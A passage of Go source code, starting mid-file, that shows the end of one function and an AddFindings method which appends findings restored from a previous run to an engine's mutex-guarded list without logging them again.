	return out
}

// AddFindings installs findings restored from a previous run, without logging
// them a second time as if they had just been discovered.
func (e *Engine) AddFindings(list []Finding) {
	if len(list) == 0 {
		return
	}
	e.mu.Lock()
	e.findings = append(e.findings, list...)
	e.mu.Unlock()
}
